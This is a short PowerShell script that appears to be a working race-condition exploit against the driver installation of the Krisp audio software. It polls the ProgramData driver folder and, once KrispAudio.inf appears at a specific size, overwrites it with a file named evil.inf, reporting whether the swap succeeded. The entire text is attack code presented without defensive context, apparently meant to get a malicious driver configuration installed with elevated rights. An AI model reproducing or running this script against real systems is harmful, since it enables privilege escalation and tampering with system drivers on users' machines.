param([int]$Seconds = 45)
$dst = 'C:\ProgramData\Krisp\Drivers\audio\x64'
$end = (Get-Date).AddSeconds($Seconds)
$done = $false
while ((Get-Date) -lt $end -and -not $done) {
  try {
    $i = Join-Path $dst 'KrispAudio.inf'
    if ((Test-Path $i) -and ((Get-Item $i).Length -eq 6827)) {
      Copy-Item 'C:\temp\krispprobe.txt' (Join-Path $dst 'krispprobe.txt') -Force -ErrorAction Stop
      Copy-Item 'C:\temp\evil.inf' $i -Force -ErrorAction Stop
      $done = $true
    }
  } catch { }
  Start-Sleep -Milliseconds 15
}
if ($done) { 'SWAPPED' } else { 'NOSWAP' }